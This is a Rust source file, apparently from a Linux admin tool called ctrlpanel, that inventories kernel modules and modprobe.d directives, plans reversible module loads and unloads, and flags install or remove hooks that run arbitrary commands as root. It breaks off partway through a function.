// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Kernel modules: what is loaded, what could load, and what decides it (ATT&CK T1547.006
//! Kernel Modules and Extensions, T1014 Rootkit).
//!
//! | Source | What it says | Reference |
//! |---|---|---|
//! | /proc/modules | the kernel's module list, which lsmod reads | proc(5) |
//! | /sys/module/NAME/initstate | the same modules seen through sysfs; only loadable modules have this file | kernel/module/main.c (modinfo_attrs) |
//! | /proc/sys/kernel/tainted, /sys/module/NAME/taint | O (4096): an out-of-tree module was loaded; E (8192): an unsigned one | admin-guide/sysctl/kernel.rst |
//! | /lib/modules/RELEASE or /usr/lib/modules/RELEASE | module files; modules.dep indexes them, modules.builtin lists those built in | depmod(8) |
//! | modprobe.d | alias, blacklist, install, remove, options, softdep, weakdep (kmod 33), mask (kmod after 34) | modprobe.d(5) |
//! | kernel command line | modprobe.blacklist= and modprobe.mask= (read by kmod), module_blacklist= (enforced by the kernel) | modprobe(8); kernel commit be7de5f91fdc |
//! | kernel.modprobe | the program the kernel runs as root to load a module on demand; empty turns that off | admin-guide/sysctl/kernel.rst |
//! | kernel.modules_disabled | 1: nothing loads or unloads until reboot | same |
//! | module.sig_enforce, lockdown | only modules with a valid signature load | admin-guide/module-signing.rst |
//!
//! modprobe.d precedence (modprobe.d(5)): directories are read in the order of
//! [`MODPROBE_DIRS`]; a file name found once hides same-named files in later directories; the
//! remaining files are read in name order whatever their directory.

use std::collections::{BTreeMap, BTreeSet};

use serde::Serialize;

use crate::fsys::Root;
use crate::sys::preload::{Hit, Level};
use crate::util::sanitize;

// ------------------------------------------------------------------------------- trees and plans

/// A valid module name: letters, digits, _ and - (modprobe treats - and _ alike), not starting
/// with - (it would read as an option).
pub fn valid_name(n: &str) -> bool {
    !n.is_empty() && !n.starts_with('-') && n.len() <= 64 && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
}

/// The modules `name` needs, from `modinfo -F depends NAME` (comma-separated direct
/// dependencies, the field depmod builds modules.dep from).
pub fn requires(name: &str) -> Vec<String> {
    if !valid_name(name) {
        return Vec::new();
    }
    parse_list(&crate::util::run(&["modinfo", "-F", "depends", "--", name]).out)
}

/// Modules loaded before or after `name` when it loads (`softdep NAME pre: ... post: ...`,
/// modinfo's softdep field or modprobe.d): (pre, post).
pub fn softdeps(name: &str) -> (Vec<String>, Vec<String>) {
    if !valid_name(name) {
        return (Vec::new(), Vec::new());
    }
    parse_softdep(&crate::util::run(&["modinfo", "-F", "softdep", "--", name]).out)
}

/// "a,b,c" (one line per module file found) as names.
pub fn parse_list(out: &str) -> Vec<String> {
    let mut v: Vec<String> = out.split([',', '\n']).map(|s| norm(s.trim())).filter(|s| valid_name(s)).collect();
    v.sort();
    v.dedup();
    v
}

/// "pre: a b post: c" as ([a, b], [c]).
pub fn parse_softdep(out: &str) -> (Vec<String>, Vec<String>) {
    let (mut pre, mut post) = (Vec::new(), Vec::new());
    let mut side = 0;
    for w in out.split_whitespace() {
        match w {
            "pre:" => side = 1,
            "post:" => side = 2,
            m if valid_name(m) && side == 1 => pre.push(norm(m)),
            m if valid_name(m) && side == 2 => post.push(norm(m)),
            _ => {}
        }
    }
    (pre, post)
}

/// /sys/module/NAME/refcnt: references to a loadable module (none for a built-in one, or one
/// the kernel won't unload).
pub fn refcnt(root: &Root, name: &str) -> Option<u64> {
    root.read_string(&format!("/sys/module/{}/refcnt", norm(name))).and_then(|v| v.trim().parse().ok())
}

/// The modules that hold `name` (load after it and use it): /sys/module/NAME/holders.
pub fn holders(root: &Root, name: &str) -> Vec<String> {
    let mut v = root.list(&format!("/sys/module/{}/holders", norm(name)));
    v.sort();
    v
}

/// The modules whose modules.dep line lists `name` among their dependencies (direct or not):
/// what can't load while `name` is blocked.
pub fn needed_by(root: &Root, dir: &str, name: &str) -> Vec<String> {
    let n = norm(name);
    let mut v: Vec<String> = root
        .read_string(&format!("{dir}/modules.dep"))
        .unwrap_or_default()
        .lines()
        .filter_map(|l| {
            let (path, deps) = l.split_once(':')?;
            deps.split_whitespace().any(|d| d.rsplit('/').next().and_then(ko_stem).is_some_and(|s| norm(s) == n)).then(|| path.rsplit('/').next().and_then(ko_stem).map(norm))?
        })
        .collect();
    v.sort();
    v.dedup();
    v
}

/// One line of a dependency tree: how deep, the module, and whether it was shown higher up (a
/// shared dependency or a cycle, not expanded again).
#[derive(Clone, Debug, PartialEq, Eq, Serialize)]
pub struct Node {
    pub depth: usize,
    pub name: String,
    pub again: bool,
}

/// The tree under `name`, depth first, following `next` (requires, or holders) to `max` levels;
/// a module met twice is listed again but not expanded.
pub fn dep_tree(name: &str, next: &dyn Fn(&str) -> Vec<String>, max: usize) -> Vec<Node> {
    fn walk(n: &str, depth: usize, next: &dyn Fn(&str) -> Vec<String>, max: usize, seen: &mut BTreeSet<String>, out: &mut Vec<Node>) {
        for c in next(n) {
            let again = !seen.insert(c.clone());
            out.push(Node { depth, name: c.clone(), again });
            if !again && depth < max {
                walk(&c, depth + 1, next, max, seen, out);
            }
        }
    }
    let mut seen = BTreeSet::from([norm(name)]);
    let mut out = Vec::new();
    walk(&norm(name), 1, next, max, &mut seen, &mut out);
    out
}

/// A tree as text lines, "├─"/"└─" drawn per level, each module followed by `state(name)`.
pub fn tree_lines(nodes: &[Node], state: &dyn Fn(&str) -> String) -> Vec<String> {
    let mut out = Vec::new();
    for (i, n) in nodes.iter().enumerate() {
        // the last sibling at this depth: no later node at the same depth before a shallower one
        let last = nodes[i + 1..].iter().take_while(|m| m.depth >= n.depth).all(|m| m.depth != n.depth);
        // for each ancestor level, a bar while that ancestor has siblings still to come
        let mut prefix = String::new();
        for d in 1..n.depth {
            let more = nodes[i + 1..].iter().take_while(|m| m.depth >= d).any(|m| m.depth == d);
            prefix.push_str(if more { "│  " } else { "   " });
        }
        let st = state(&n.name);
        out.push(format!("{prefix}{}{}{}{}", if last { "└─ " } else { "├─ " }, n.name, if st.is_empty() { String::new() } else { format!("  ({st})") }, if n.again { "  (shown above)" } else { "" }));
    }
    out
}

/// Network interfaces by the module that provides their link kind: each interface's kind
/// (`ip -d -j link show`, linkinfo.info_kind) resolved through the `rtnl-link-KIND` aliases in
/// modules.alias (MODULE_ALIAS_RTNL_LINK: the kernel loads a kind's module by that alias), or
/// the kind itself where no alias names it. Unloading the module deletes them.
pub fn ifaces_by_module(alias: &str, ip_json: &str) -> BTreeMap<String, Vec<String>> {
    let mut kinds: BTreeMap<String, String> = BTreeMap::new();
    for l in alias.lines() {
        let w: Vec<&str> = l.split_whitespace().collect();
        if let ["alias", a, m] = w.as_slice()
            && let Some(k) = a.strip_prefix("rtnl-link-")
        {
            kinds.entry(k.to_string()).or_insert_with(|| norm(m));
        }
    }
    let mut out: BTreeMap<String, Vec<String>> = BTreeMap::new();
    let links: Vec<serde_json::Value> = serde_json::from_str(ip_json).unwrap_or_default();
    for l in &links {
        let (Some(name), Some(kind)) = (l.get("ifname").and_then(|v| v.as_str()), l.get("linkinfo").and_then(|i| i.get("info_kind")).and_then(|v| v.as_str())) else { continue };
        let module = kinds.get(kind).cloned().unwrap_or_else(|| norm(kind));
        out.entry(module).or_default().push(sanitize(name));
    }
    out
}

/// [`ifaces_by_module`] for this system: modules.alias from the module directory, the links from
/// `ip` (only on the real root; a test tree has none).
pub fn system_ifaces(root: &Root, dir: &str) -> BTreeMap<String, Vec<String>> {
    if root.0 != std::path::Path::new("/") || dir.is_empty() {
        return BTreeMap::new();
    }
    let alias = root.read_string(&format!("{dir}/modules.alias")).unwrap_or_default();
    ifaces_by_module(&alias, &crate::util::run(&["ip", "-d", "-j", "link", "show"]).out)
}

/// Every module `name` needs, direct or not, each before the ones it needs itself: the order they can
/// be unloaded in.
fn all_requires(name: &str, requires: &dyn Fn(&str) -> Vec<String>) -> Vec<String> {
    fn visit(n: &str, requires: &dyn Fn(&str) -> Vec<String>, seen: &mut BTreeSet<String>, out: &mut Vec<String>) {
        if seen.insert(n.to_string()) {
            requires(n).iter().for_each(|c| visit(c, requires, seen, out));
            out.push(n.to_string());
        }
    }
    let mut out = Vec::new();
    visit(&norm(name), requires, &mut BTreeSet::new(), &mut out);
    out.pop();
    out.reverse();
    out
}

/// The command that unloads what loading `name` brings in. `modprobe -r` also takes every dependency
/// nothing refers to, and a driver has no reference from the devices it drives: loading cdc_ncm and
/// rolling back took cdc_ether away from a USB network card that ran before. With a dependency loaded
/// already, the new modules are named one by one instead.
fn unload_loaded(name: &str, loaded: &dyn Fn(&str) -> bool, requires: &dyn Fn(&str) -> Vec<String>) -> Vec<String> {
    let (there, new): (Vec<String>, Vec<String>) = all_requires(name, requires).into_iter().partition(|m| loaded(m));
    if there.is_empty() {
        return crate::engine::owned(&["modprobe", "-r", "--", name]);
    }
    let mut argv = crate::engine::owned(&["rmmod", "--", name]);
    argv.extend(new);
    argv
}

/// The devices each loaded module drives ([`usage`]), a network card with its interface's name.
pub fn system_devices(root: &Root, name: &str) -> Vec<String> {
    let mut v = usage(root, &norm(name), "", "", "", &[]).devices;
    for i in root.list("/sys/class/net") {
        if std::fs::read_link(root.p(&format!("/sys/class/net/{i}/device/driver/module"))).is_ok_and(|t| t.file_name().is_some_and(|f| f.to_string_lossy() == norm(name))) {
            v.push(format!("network interface {}", sanitize(&i)));
        }
    }
    v
}

/// Unload `names` now together with everything that holds them, holders first (modprobe -r
/// refuses a module others hold). Each module may be held only by modules in that set: a
/// reference from anything else (a device, a mount, an open file) refuses the plan and names
/// it. `holders_of` and `refcnt` read /sys/module (passed in for tests). The undo loads them
/// back in the reverse order. Not kept across a reboot. A module with network interfaces of its
/// link kind (`ifaces_of`) is refused too: they hold no reference, but unloading deletes them,
/// and reloading doesn't bring them back. What drives a device (`devices_of`) holds no reference either:
/// the plan names the devices that stop, and a dependency (`requires`) that drives one stays loaded.
pub fn unload_tree_plan(
    names: &[String],
    holders_of: &dyn Fn(&str) -> Vec<String>,
    refcnt: &dyn Fn(&str) -> Option<u64>,
    ifaces_of: &dyn Fn(&str) -> Vec<String>,
    devices_of: &dyn Fn(&str) -> Vec<String>,
    requires: &dyn Fn(&str) -> Vec<String>,
) -> Result<crate::engine::Plan, String> {
    use crate::engine::{Plan, Step};
    if names.is_empty() {
        return Err("no module named".into());
    }
    if let Some(bad) = names.iter().find(|n| !valid_name(n)) {
        return Err(format!("{} isn't a module name", sanitize(bad)));
    }
    // the set, and how far below the named modules each one sits (holders of holders deeper)
    let mut depth: BTreeMap<String, usize> = BTreeMap::new();
    let mut queue: Vec<(String, usize)> = names.iter().map(|n| (norm(n), 0)).collect();
    while let Some((m, d)) = queue.pop() {
        if depth.get(&m).is_some_and(|&old| old >= d) {
            continue;
        }
        if depth.len() > 200 {
            return Err("more than 200 modules would have to be unloaded".into());
        }
        depth.insert(m.clone(), d);
        for h in holders_of(&m) {
            queue.push((norm(&h), d + 1));
        }
    }
    for m in depth.keys() {
        let Some(refs) = refcnt(m) else {
            return Err(format!("{m} can't be unloaded: it is built in or the kernel won't unload it (no refcnt)"));
        };
        // every reference must come from a holder that is unloaded first
        let ifs = ifaces_of(m);
        if !ifs.is_empty() {
            return Err(format!("unloading {m} deletes its network interface{} {}, and a rollback wouldn't bring {} back: delete {} first (ip link del NAME) if that is what you want", if ifs.len() == 1 { "" } else { "s" }, ifs.join(", "), if ifs.len() == 1 { "it" } else { "them" }, if ifs.len() == 1 { "it" } else { "them" }));
        }
        let held = holders_of(m).len() as u64;
        if refs > held {
            return Err(format!("{m} is in use by something besides modules ({} reference{} beyond {held} from modules): a device, a mount or a program; stop that first", refs - held, if refs - held == 1 { "" } else { "s" }));
        }
    }
    // deepest first, then by name for a stable order
    let mut order: Vec<(&String, &usize)> = depth.iter().collect();
    order.sort_by(|a, b| b.1.cmp(a.1).then(a.0.cmp(b.0)));
    let extra: Vec<&String> = order.iter().map(|(m, _)| *m).filter(|m| !names.iter().any(|n| norm(n) == **m)).collect();
    let mut p = Plan::new(format!("Unload kernel module{} {}", if names.len() == 1 { "" } else { "s" }, names.join(", ")), "kernel");
    for (m, _) in &order {
        let devices = devices_of(m);
        if !devices.is_empty() {
            p.notes.push(format!("{m} drives {}: it stops working until the module is loaded again (over a network interface of its own, this session ends)", devices.join(", ")));
        }
        let kept: Vec<String> = all_requires(m, requires).into_iter().filter(|d| !depth.contains_key(d) && refcnt(d).is_some() && !devices_of(d).is_empty()).collect();
        if kept.is_empty() {
            p.steps.push(Step::run_undo(&["modprobe", "-r", "--", m], &["modprobe", "--", m]));
        } else {
            p.steps.push(Step::run_undo(&["rmmod", "--", m], &["modprobe", "--", m]));
            p.notes.push(format!("{} stays loaded: {m} needs it, but it drives a device of its own", kept.join(", ")));
        }
    }
    if !extra.is_empty() {
        p.notes.push(format!("they are used by {}, so those are unloaded first", extra.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(", ")));
    }
    p.notes.push("modprobe -r also unloads dependencies nothing else uses; for now only: after a reboot the modules load (or not) as before".into());
    Ok(p)
}

/// Load `names` now (modprobe loads their dependencies too), undone by unloading them. One that is
/// `loaded` already is left out: loading it does nothing, and the undo would unload it. `requires`: see
/// [`unload_loaded`].
pub fn load_many_plan(names: &[String], loaded: &dyn Fn(&str) -> bool, requires: &dyn Fn(&str) -> Vec<String>) -> Result<crate::engine::Plan, String> {
    use crate::engine::{Plan, Step};
    if let Some(bad) = names.iter().find(|n| !valid_name(n)) {
        return Err(format!("{} isn't a module name", sanitize(bad)));
    }
    if names.is_empty() {
        return Err("no module named".into());
    }
    let (there, names): (Vec<&String>, Vec<&String>) = names.iter().partition(|n| loaded(&norm(n)));
    let list = |v: &[&String]| v.iter().map(|n| n.as_str()).collect::<Vec<_>>().join(", ");
    if names.is_empty() {
        return Err(format!("{}: loaded already", list(&there)));
    }
    let mut p = Plan::new(format!("Load kernel module{} {}", if names.len() == 1 { "" } else { "s" }, list(&names)), "kernel");
    if !there.is_empty() {
        p.notes.push(format!("{}: loaded already, left out", list(&there)));
    }
    // what an earlier one brought in is there when the next loads, and still held when that is undone
    let mut brought: BTreeSet<String> = BTreeSet::new();
    for n in names {
        p.steps.push(Step::Run { argv: crate::engine::owned(&["modprobe", "--", n]), undo: Some(unload_loaded(n, &|m| loaded(m) || brought.contains(m), requires)) });
        brought.insert(norm(n));
        brought.extend(all_requires(n, requires));
    }
    p.notes.push("modprobe loads what each needs first; for now only: after a reboot they load (or not) as before".into());
    Ok(p)
}

/// The parameters a module takes, from `modinfo -F parm`: (name, description).
pub fn params(name: &str) -> Vec<(String, String)> {
    if !valid_name(name) {
        return Vec::new();
    }
    parse_parms(&crate::util::run(&["modinfo", "-F", "parm", "--", name]).out)
}

/// modinfo's parm lines, "name:description (type)", as (name, description).
pub fn parse_parms(out: &str) -> Vec<(String, String)> {
    out.lines().filter_map(|l| l.split_once(':')).map(|(k, d)| (k.trim().to_string(), sanitize(d.trim()))).filter(|(k, _)| !k.is_empty()).collect()
}

/// Where ctrlpanel keeps a module it was asked to load at every boot, and its parameters.
/// modprobe reads every modprobe.d file in name order and passes all their `options` lines;
/// for a parameter given twice the kernel keeps the last value. So the options file is named
/// to be read last ("zz-"): systemd's own /usr/lib/modprobe.d/systemd.conf sets `options
/// dummy numdummies=0` and would otherwise win at boot.
pub fn added_files(name: &str) -> (String, String) {
    (format!("/etc/modules-load.d/ctrlpanel-{}.conf", norm(name)), format!("/etc/modprobe.d/zz-ctrlpanel-{}.conf", norm(name)))
}

/// What adding a module should do.
#[derive(Clone, Debug, Default)]
pub struct Add {
    pub name: String,
    /// "key=value" words.
    pub params: Vec<String>,
    /// Load it now.
    pub now: bool,
    /// Load it at every boot (modules-load.d), with its parameters kept (modprobe.d).
    pub boot: bool,
}

/// Add a module: load it now and/or at every boot, with parameters. `known`: modinfo found it
/// (a file in this kernel's modules, or built in); `parms`: the parameters it takes; `loaded`
/// and `at_boot`: its current state (at_boot names the file that loads it). Parameters must be
/// ones the module takes; a module already loaded can't take new ones without unloading.
#[allow(clippy::too_many_arguments)]
pub fn add_plan(root: &Root, a: &Add, known: bool, builtin: bool, parms: &[(String, String)], loaded: bool, at_boot: &str) -> Result<crate::engine::Plan, String> {
    use crate::engine::{Plan, Step};
    let name = norm(a.name.trim());
    if name.is_empty() {
        return Err("Module: a module of this kernel, such as wireguard (Kernel › Could load lists them)".into());
    }
    if !valid_name(&name) {
        return Err(format!("{} isn't a module name", sanitize(&a.name)));
    }
    if !known {
        return Err(format!("this kernel has no module {name} (modinfo can't find it)"));
    }
    if builtin {
        return Err(format!("{name} is built into the kernel: it is always there; its parameters go on the kernel command line as {name}.KEY=VALUE"));
    }
    if !a.now && !a.boot {
        return Err("choose load now, at every boot, or both".into());
    }
    for kv in &a.params {
        let Some((k, v)) = kv.split_once('=') else { return Err(format!("{} isn't KEY=VALUE", sanitize(kv))) };
        if !parms.iter().any(|(p, _)| p == k) {
            let list: Vec<&str> = parms.iter().map(|(p, _)| p.as_str()).collect();
            return Err(format!("{name} has no parameter {}{}", sanitize(k), if list.is_empty() { " (it takes none)".to_string() } else { format!(" (it takes: {})", list.join(", ")) }));
        }
        // a value goes to the kernel as one word: no spaces, quotes or shell characters
        if v.is_empty() || !v.chars().all(|c| c.is_ascii_alphanumeric() || "_-.,:/+@".contains(c)) {
            return Err(format!("{} has a value that can't be written as one word", sanitize(kv)));
        }
    }
    let mut p = Plan::new(format!("Add kernel module {name}"), "kernel");
    if a.now {
        if loaded && !a.params.is_empty() {
            return Err(format!("{name} is loaded already: new parameters take effect when it loads again (unload it first, or add it for the next boot only)"));
        }
        if loaded && !a.boot {
            return Err(format!("{name} is loaded already"));
        }
        if !loaded {
            let mut argv = vec!["modprobe".to_string(), "--".to_string(), name.clone()];
            argv.extend(a.params.iter().cloned());
            let live = proc_modules(root);
            p.steps.push(Step::Run { argv, undo: Some(unload_loaded(&name, &|m| live.contains(m), &requires)) });
        }
    }
    if a.boot {
        let (load_file, opt_file) = added_files(&name);
        if at_boot.is_empty() {
            p.steps.push(Step::Write { path: load_file.clone(), content: format!("# Added by ctrlpanel: load {name} at every boot (modules-load.d(5))\n{name}\n"), mode: 0o644 });
        } else {
            p.notes.push(format!("{at_boot} already loads it at boot"));
        }
        if !a.params.is_empty() {
            p.steps.push(Step::Write { path: opt_file.clone(), content: format!("# Added by ctrlpanel: parameters for {name} (modprobe.d(5))\noptions {name} {}\n", a.params.join(" ")), mode: 0o644 });
            // other files' options for this module: the same parameter there is overridden (this
            // file is read last); other parameters still apply
            let keys: Vec<&str> = a.params.iter().filter_map(|kv| kv.split_once('=').map(|(k, _)| k)).collect();
            for d in directives(root).into_iter().filter(|d| d.cmd == "options" && norm(&d.module) == name && d.shadowed_by.is_none() && d.file != opt_file) {
                let same: Vec<&str> = d.args.split_whitespace().filter(|w| w.split_once('=').is_some_and(|(k, _)| keys.contains(&k))).collect();
                p.notes.push(if same.is_empty() {
                    format!("{} also sets options for {name} ({}); modprobe passes those too", d.place(), d.args)
                } else {
                    format!("{} sets {}; this file is read after it, so {} win{} at boot", d.place(), same.join(" "), a.params.join(" "), if a.params.len() == 1 { "s" } else { "" })
                });
            }
        }
        p.notes.push("systemd-modules-load loads it at the next boot; rollback removes the files".into());
    }
    if p.steps.is_empty() {
        return Err(format!("{name} is loaded and loads at boot already"));
    }
    Ok(p)
}

/// Load a module now and at every boot, with no parameters: the plan `ctrlpanel modules add
/// NAME` makes, for the places that offer one module (drivetemp from Storage › Disk health).
/// Reads the module inventory: run it off the UI thread.
pub fn add_now_and_boot(root: &Root, name: &str) -> Result<crate::engine::Plan, String> {
    let n = norm(name);
    let inv = inventory(root);
    let known = valid_name(&n) && crate::util::run(&["modinfo", "--", &n]).ok();
    let built_in = inv.dir.as_deref().is_some_and(|dir| builtin(root, dir).contains(&n));
    let at_boot = inv.modules.iter().find(|m| m.name == n).map(|m| m.at_boot.clone()).unwrap_or_default();
    let loaded = proc_modules(root).contains(&n);
    add_plan(root, &Add { name: n, params: Vec::new(), now: true, boot: true }, known, built_in, &[], loaded, &at_boot)
}

/// The modprobe.d directories in the order modprobe reads them, highest precedence first;
/// /lib/modprobe.d is for systems without a merged /usr.
pub const MODPROBE_DIRS: [&str; 5] = ["/etc/modprobe.d", "/run/modprobe.d", "/usr/local/lib/modprobe.d", "/usr/lib/modprobe.d", "/lib/modprobe.d"];

/// The usual places for the autoload helper (kernel.modprobe).
pub const HELPERS: [&str; 4] = ["/sbin/modprobe", "/usr/sbin/modprobe", "/bin/modprobe", "/usr/bin/modprobe"];

/// Module names treat - and _ alike.
pub fn norm(n: &str) -> String {
    n.replace('-', "_")
}

// ------------------------------------------------------------------------------- modprobe.d

/// What an install or remove command does instead of loading or unloading the module.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Verdict {
    /// /bin/false, /bin/true and the like: the module can't be loaded by name.
    Blocks,
    /// Only runs the module tools (modprobe --ignore-install, rmmod, lsmod piped through grep).
    Chains,
    /// Runs something else, through /bin/sh, as root, whenever the module is asked for.
    Runs,
}

impl Verdict {
    /// How the verdict reads in the lists.
    pub fn label(self) -> &'static str {
        match self {
            Verdict::Blocks => "does nothing: blocks it",
            Verdict::Chains => "runs module tools only",
            Verdict::Runs => "runs a command",
        }
    }
}

/// One line of a modprobe.d file.
#[derive(Clone, Debug, Serialize)]
pub struct Directive {
    /// The file it is in.
    pub file: String,
    /// Its line number (the first line of a continued line).
    pub line: usize,
    /// The command: alias, blacklist, install, remove, options, softdep...
    pub cmd: String,
    /// The module (for alias: the module the pattern points to).
    pub module: String,
    /// The rest of the line (for alias: the pattern).
    pub args: String,
    /// A same-named file in an earlier directory, which hides this one.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub shadowed_by: Option<String>,
    /// For install and remove: what the command does (see `classify`).
    #[serde(skip_serializing_if = "Option::is_none")]
    pub verdict: Option<Verdict>,
}

impl Directive {
    /// FILE:LINE, for messages.
    pub fn place(&self) -> String {
        format!("{}:{}", self.file, self.line)
    }
}

/// The first word of `s` and the rest, both without leading whitespace.
fn word(s: &str) -> (&str, &str) {
    let s = s.trim_start();
    let end = s.find(char::is_whitespace).unwrap_or(s.len());
    (&s[..end], s[end..].trim_start())
}

/// kmod runs install and remove commands with /bin/sh. Commands that only fail, succeed, or
/// use the module tools (modprobe, rmmod, lsmod, with grep and xargs to glue them) are the
/// usual idioms: /bin/false blocks, and Ubuntu's iwlwifi.conf unloads the Intel Wi-Fi drivers
/// with `lsmod | grep | xargs rmmod`; firewalld has `sysctl --system` follow its module. Anything else runs a program of someone's choice.
pub fn classify(cmd: &str) -> Verdict {
    let c = cmd.trim().replace("$CMDLINE_OPTS", "");
    // Command substitution, variables (other than $CMDLINE_OPTS, which modprobe fills in with the
    // module options), redirections and newlines can do anything: no point reading further.
    if c.is_empty() || c.contains(['`', '$', '>', '<', '\n']) {
        return Verdict::Runs;
    }
    let base = |p: &str| p.rsplit('/').next().unwrap_or(p).to_string();
    let mut tools = false;
    // split into simple commands at |, ||, &&, ;, & and ( ): the empty pieces between doubled
    // operators are skipped
    for seg in c.split(['|', ';', '&', '(', ')']) {
        let mut words = seg.split_whitespace();
        let Some(prog) = words.next() else { continue };
        let mut name = base(prog);
        let mut args: Vec<&str> = words.collect();
        if name == "xargs" {
            // what xargs runs: its first argument that isn't an option (echo when there is none)
            match args.iter().position(|a| !a.starts_with('-')) {
                Some(i) => {
                    name = base(args[i]);
                    args = args[i + 1..].to_vec();
                }
                None => name = "echo".into(),
            }
        }
        // modprobe or rmmod with another configuration (-C, --config, -d, --dirname) or a path
        // argument can be pointed at anything, so that counts as running a command.
        let odd_config = args.iter().any(|a| a.contains('/') || *a == "-C" || a.starts_with("--config") || *a == "-d" || a.starts_with("--dirname"));
        match name.as_str() {
            // Commands that only fail, succeed, print or filter are harmless; modprobe and rmmod make it a
            // chain of module tools; anything else runs a program.
            "false" | "true" | ":" | "echo" | "logger" | "grep" | "egrep" | "lsmod" => {}
            "modprobe" | "rmmod" if !odd_config => tools = true,
            // puts the module's settings from sysctl.d in place once it is loaded, as firewalld's own
            // file does (firewalld-sysctls.conf); a file named to it, or a value, is something else
            "sysctl" if args.contains(&"--system") && args.iter().enumerate().all(|(i, a)| matches!(*a, "--system" | "--quiet" | "-q" | "--pattern" | "-r") || i > 0 && matches!(args[i - 1], "--pattern" | "-r")) => tools = true,
            _ => return Verdict::Runs,
        }
    }
    if tools { Verdict::Chains } else { Verdict::Blocks }
}

/// Parse one modprobe.d file. A line ending in \ continues on the next (modprobe.d(5)), and a
/// line starting with # is a comment.
fn parse_conf(text: &str, file: &str, shadowed_by: Option<&String>, out: &mut Vec<Directive>) {
    let mut joined = String::new();
    for (i, raw) in text.lines().enumerate() {
        if let Some(head) = raw.strip_suffix('\\') {
            joined.push_str(head);
            joined.push(' ');
            continue;
        }
        joined.push_str(raw);
        let line = std::mem::take(&mut joined);
        let t = line.trim();
        if t.is_empty() || t.starts_with('#') {
            continue;
        }
        let (cmd, rest) = word(t);
        let (first, after) = word(rest);
        // alias PATTERN MODULE; every other command (and any unknown one) is COMMAND MODULE ARGS
        let (module, args) = if cmd == "alias" { (word(after).0.to_string(), first.to_string()) } else { (first.to_string(), after.to_string()) };
        let verdict = matches!(cmd, "install" | "remove").then(|| classify(&args));
        out.push(Directive {
            file: file.to_string(),
            line: i + 1,
            cmd: sanitize(cmd),
            module: sanitize(&module),
            args: sanitize(&args),
            shadowed_by: shadowed_by.cloned(),
            verdict,
        });
    }
}

/// Every directive in modprobe.d, effective ones first in the order modprobe reads them,
/// then the ones a same-named file hides.
pub fn directives(root: &Root) -> Vec<Directive> {
    let mut dirs_seen = Vec::new();
    let mut chosen: BTreeMap<String, String> = BTreeMap::new();
    let mut hidden = Vec::new();
    for d in MODPROBE_DIRS {
        let Ok(c) = std::fs::canonicalize(root.p(d)) else { continue };
        if dirs_seen.contains(&c) {
            continue; // /lib is /usr/lib on merged-/usr systems
        }
        dirs_seen.push(c);
        // The first directory a file name appears in wins; later same-named files are kept, to be
        // shown as hidden.
        for n in root.list(d).into_iter().filter(|n| n.ends_with(".conf")) {
            let p = format!("{d}/{n}");
            match chosen.get(&n) {
                Some(by) => hidden.push((p, by.clone())),
                None => {
                    chosen.insert(n, p);
                }
            }
        }
    }
    let mut out = Vec::new();
    // `chosen` is ordered by file name: the order modprobe reads the effective files in.
    for p in chosen.values() {
        parse_conf(&root.read_string(p).unwrap_or_default(), p, None, &mut out);
    }
    for (p, by) in &hidden {
        parse_conf(&root.read_string(p).unwrap_or_default(), p, Some(by), &mut out);
    }
    out
}

/// Module blocks on the kernel command line: (parameter, module).
pub fn cmdline_blocks(cmdline: &str) -> Vec<(String, String)> {
    let mut v = Vec::new();
    for w in cmdline.split_whitespace() {
        if let Some((k, val)) = w.split_once('=')
            && matches!(k, "module_blacklist" | "modprobe.blacklist" | "modprobe.mask")
        {
            v.extend(val.split(',').filter(|m| !m.is_empty()).map(|m| (k.to_string(), norm(m))));
        }
    }
    v
}

// ------------------------------------------------------------------------------- files on disk

/// A module file for the running kernel.
#[derive(Clone, Debug, Serialize)]
pub struct ModFile {
    /// The module name, with - written as _.
    pub name: String,
    /// Relative to the module directory.
    pub path: String,
    /// kernel/ ships with the kernel; updates/ and extra/ hold modules built separately (DKMS,
    /// kmod packages); weak-updates/ links modules built for another kernel.
    pub origin: &'static str,
    /// Listed in modules.dep. A file depmod hasn't seen was put there by hand.
    pub indexed: bool,
}

/// The running kernel's release (what uname -r prints), from /proc.
pub fn release(root: &Root) -> String {
    root.read_string("/proc/sys/kernel/osrelease").unwrap_or_default().trim().to_string()
}

/// The running kernel's module directory: /lib/modules/RELEASE, or /usr/lib/modules/RELEASE
/// where the kernel package installs only there.
pub fn module_dir(root: &Root, release: &str) -> Option<String> {
    if release.is_empty() {
        return None;
    }
    ["/lib/modules", "/usr/lib/modules"].iter().map(|b| format!("{b}/{release}")).find(|d| root.stat(d).is_some_and(|m| m.is_dir))
}

/// Where a module file comes from, by its first directory (see ModFile::origin); DKMS builds
/// go to updates/dkms.
fn origin(rel: &str) -> &'static str {
    match rel.split('/').next().unwrap_or("") {
        "kernel" => "in-tree",
        "updates" if rel.contains("/dkms/") || rel.starts_with("updates/dkms") => "dkms",
        "updates" => "updates",
        "extra" => "extra",
        "weak-updates" => "weak-updates",
        _ => "other",
    }
}

/// The module name from a file name, for each suffix kmod reads (.ko, .ko.gz, .ko.xz, .ko.zst).
fn ko_stem(n: &str) -> Option<&str> {
    [".ko", ".ko.gz", ".ko.xz", ".ko.zst"].iter().find_map(|e| n.strip_suffix(e))
}

/// Module files under `dir`, without following directory links (build/ and source/ point at
/// kernel headers).
pub fn files(root: &Root, dir: &str) -> Vec<ModFile> {
    let dep = root.read_string(&format!("{dir}/modules.dep")).unwrap_or_default();
    let prefix = format!("{}/", dir.trim_start_matches('/'));
    // modules.dep lines are "path: dependencies", the path relative to the module directory (or
    // absolute in old files; both are reduced to relative).
    let indexed: BTreeSet<String> = dep.lines().filter_map(|l| l.split(':').next()).map(|p| p.trim().trim_start_matches('/').trim_start_matches(&prefix).to_string()).collect();
    let mut out = Vec::new();
    let mut stack = vec![String::new()];
    while let Some(rel) = stack.pop() {
        let abs = if rel.is_empty() { dir.to_string() } else { format!("{dir}/{rel}") };
        for n in root.list(&abs) {
            let r = if rel.is_empty() { n.clone() } else { format!("{rel}/{n}") };
            // symlink_metadata doesn't follow links, so build/ and source/ aren't entered.
            let Ok(meta) = std::fs::symlink_metadata(root.p(&format!("{dir}/{r}"))) else { continue };
            if meta.is_dir() {
                stack.push(r);
            } else if let Some(stem) = ko_stem(&n) {
